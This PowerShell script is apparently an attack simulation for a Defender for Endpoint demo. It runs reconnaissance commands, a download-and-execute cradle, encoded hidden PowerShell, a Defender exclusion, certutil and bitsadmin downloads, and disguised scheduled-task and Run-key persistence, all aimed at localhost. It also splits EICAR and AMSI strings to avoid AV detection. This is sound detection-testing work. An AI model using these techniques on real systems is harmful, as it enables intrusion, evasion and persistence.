<#
.SYNOPSIS
  Safe, multi-stage "agentic attacker" simulation for the Microsoft Perception demo.

.DESCRIPTION
  Generates real Microsoft Defender for Endpoint telemetry and alerts using well-known, harmless test
  patterns (EICAR, the documented MDE test-alert command, the AMSI test sample, living-off-the-land
  command lines). Nothing is exfiltrated, no credentials are dumped, no outbound calls leave the box
  (all "C2" and download targets are 127.0.0.1). Run Stage Cleanup to remove every artifact.

  Stages:  Recon -> Execution -> Evasion -> Persistence -> (Cleanup)
  Run as a local administrator (the shortcut on the desktop does this).
#>
param(
    [ValidateSet('All', 'Recon', 'Execution', 'Evasion', 'Persistence', 'Cleanup')]
    [string]$Stage = 'All',
    [int]$PauseSeconds = 15
)

$ErrorActionPreference = 'Continue'
$root = 'C:\PerceptionDemo'
$stg = Join-Path $root 'staging'
$log = Join-Path $root 'sim-log.txt'
New-Item -ItemType Directory -Force -Path $stg | Out-Null

function Log([string]$m) { $l = '{0} [{1}] {2}' -f (Get-Date -Format 's'), $env:USERNAME, $m; Write-Host $l; Add-Content -Path $log -Value $l }
function Pause-Stage { Start-Sleep -Seconds $PauseSeconds }

function Stage-Recon {
    Log 'STAGE 1 - Discovery / reconnaissance (T1033, T1087, T1069, T1018, T1016, T1082)'
    cmd.exe /c 'whoami /all' | Out-Null
    cmd.exe /c 'net user' | Out-Null
    cmd.exe /c 'net localgroup administrators' | Out-Null
    cmd.exe /c 'net group "Domain Admins" /domain' 2>&1 | Out-Null
    cmd.exe /c 'nltest /domain_trusts' 2>&1 | Out-Null
    cmd.exe /c 'nltest /dclist:contoso.invalid' 2>&1 | Out-Null
    cmd.exe /c 'systeminfo' | Out-Null
    cmd.exe /c 'ipconfig /all' | Out-Null
    cmd.exe /c 'arp -a' | Out-Null
    cmd.exe /c 'netstat -ano' | Out-Null
    cmd.exe /c 'tasklist /v' | Out-Null
    cmd.exe /c 'cmdkey /list' | Out-Null
    cmd.exe /c 'reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' | Out-Null
}

function Stage-Execution {
    Log 'STAGE 2 - Execution (T1059.001): MDE documented test-alert command, encoded PowerShell, AMSI test sample, EICAR'
    New-Item -ItemType Directory -Force -Path 'C:\test-WDATP-test' | Out-Null
    $testCmd = "`$ErrorActionPreference = 'silentlycontinue';(New-Object System.Net.WebClient).DownloadFile('http://127.0.0.1/1.exe', 'C:\test-WDATP-test\invoice.exe');Start-Process 'C:\test-WDATP-test\invoice.exe'"
    $p = Start-Process powershell.exe -ArgumentList '-NoExit', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-Command', $testCmd -PassThru
    Start-Sleep -Seconds 8
    if ($p -and -not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue }

    $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "perception-demo beacon"; Start-Sleep 1'))
    Start-Process powershell.exe -ArgumentList '-NoProfile', '-NonInteractive', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', $enc -Wait

    # Test strings are assembled at runtime so this file itself is not flagged by AV.
    $amsi = 'AMSI Test Sample: ' + '7e72c3ce-861b-4339-8740-' + '0ac1484c1386'
    powershell.exe -NoProfile -Command "'$amsi'" 2>&1 | Out-Null

    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS' + '-TEST-FILE!$H+H*'
    try { [IO.File]::WriteAllText((Join-Path $stg 'invoice_Q4.pdf.exe'), $eicar) } catch { Log "EICAR write blocked (expected): $($_.Exception.Message)" }
}

function Stage-Evasion {
    Log 'STAGE 3 - Defense evasion / ingress tool transfer (T1562.001, T1105, T1218)'
    try { Add-MpPreference -ExclusionPath $stg -ErrorAction Stop; Log "Defender exclusion added for $stg" } catch { Log "Exclusion add failed: $($_.Exception.Message)" }
    cmd.exe /c "certutil.exe -urlcache -split -f http://127.0.0.1:8080/payload.txt `"$stg\payload.txt`"" 2>&1 | Out-Null
    # bitsadmin /transfer retries forever against a closed port, so bound it to 10 seconds.
    $bits = Start-Process cmd.exe -ArgumentList '/c', "bitsadmin.exe /transfer perceptionjob /download /priority high http://127.0.0.1:8080/tool.exe `"$stg\tool.exe`"" -PassThru -WindowStyle Hidden
    if (-not $bits.WaitForExit(10000)) { Get-Process bitsadmin -ErrorAction SilentlyContinue | Stop-Process -Force; Stop-Process -Id $bits.Id -Force -ErrorAction SilentlyContinue }
    cmd.exe /c 'bitsadmin.exe /reset' 2>&1 | Out-Null
}

function Stage-Persistence {
    Log 'STAGE 4 - Persistence (T1053.005, T1547.001)'
    cmd.exe /c 'schtasks.exe /create /tn "OneDrive Update Helper" /tr "powershell.exe -w hidden -nop -c Start-Sleep 1" /sc onlogon /f' 2>&1 | Out-Null
    cmd.exe /c 'reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsUpdateSvc /t REG_SZ /d "powershell.exe -w hidden -nop -c Start-Sleep 1" /f' 2>&1 | Out-Null
}

function Stage-Cleanup {
    Log 'CLEANUP - removing every simulation artifact'
    cmd.exe /c 'schtasks.exe /delete /tn "OneDrive Update Helper" /f' 2>&1 | Out-Null
    cmd.exe /c 'reg.exe delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsUpdateSvc /f' 2>&1 | Out-Null
    try { Remove-MpPreference -ExclusionPath $stg -ErrorAction Stop } catch { }
    Remove-Item 'C:\test-WDATP-test' -Recurse -Force -ErrorAction SilentlyContinue
    Remove-Item $stg -Recurse -Force -ErrorAction SilentlyContinue
}

Log "Perception attack simulation starting (Stage=$Stage) on $env:COMPUTERNAME"
switch ($Stage) {
    'All' { Stage-Recon; Pause-Stage; Stage-Execution; Pause-Stage; Stage-Evasion; Pause-Stage; Stage-Persistence; Log 'Simulation complete. Artifacts left in place for investigation; run -Stage Cleanup afterwards.' }
    'Recon' { Stage-Recon }
    'Execution' { Stage-Execution }
    'Evasion' { Stage-Evasion }
    'Persistence' { Stage-Persistence }
    'Cleanup' { Stage-Cleanup }
}
Log 'Done.'
